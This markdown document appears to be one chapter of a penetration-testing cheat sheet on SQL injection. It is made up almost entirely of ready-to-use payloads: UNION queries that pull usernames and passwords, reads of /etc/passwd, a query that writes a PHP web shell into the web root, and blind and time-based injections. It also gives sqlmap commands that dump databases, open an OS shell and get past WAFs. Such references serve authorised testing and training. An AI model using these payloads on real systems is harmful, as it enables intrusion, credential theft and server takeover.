# 06 — SQL Injection

[← Back to index](README.md)

## 6.1 Manual SQL Injection

```sql
-- Detection payloads
'
' OR '1'='1
' OR 1=1--
' OR 1=1#
1' AND SLEEP(5)--

-- UNION-based — find number of columns
' ORDER BY 1--          -- (increase until error)
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--

-- UNION-based — extract data
' UNION SELECT username,password FROM users--
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--

-- Read file (MySQL)
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL--

-- Write file (MySQL — if writable)
' UNION SELECT '<?php system($_GET[cmd]); ?>',NULL INTO OUTFILE '/var/www/html/shell.php'--

-- Boolean-based blind
' AND 1=1--             -- true  — page loads normally
' AND 1=2--             -- false — page changes

-- Time-based blind
' AND SLEEP(5)--                         -- MySQL
'; WAITFOR DELAY '0:0:5'--               -- MSSQL
' AND 1=(SELECT 1 FROM pg_sleep(5))--    -- PostgreSQL
```

## 6.2 sqlmap — Automated SQLi

```bash
# GET parameter
sqlmap -u 'http://TARGET/page?id=1' --batch --dbs

# POST parameter
sqlmap -u 'http://TARGET/login' --data='user=admin&pass=test' --batch --dbs

# From Burp Suite request file
sqlmap -r request.txt --batch --dbs

# Enumerate and dump
sqlmap -u 'http://TARGET/page?id=1' -D database -T users --dump --batch

# OS command execution
sqlmap -u 'http://TARGET/page?id=1' --os-shell --batch

# WAF bypass
sqlmap -u 'http://TARGET/page?id=1' --tamper=space2comment,randomcase --level=5 --risk=3

# Cookie injection
sqlmap -u 'http://TARGET/' --cookie='session=abc123' -p session --batch --dbs
```

---

[← Prev: 05 — Web Application Attacks](05-web-application-attacks.md) | [Next: 07 — Client-Side Attacks →](08-client-side-attacks.md)
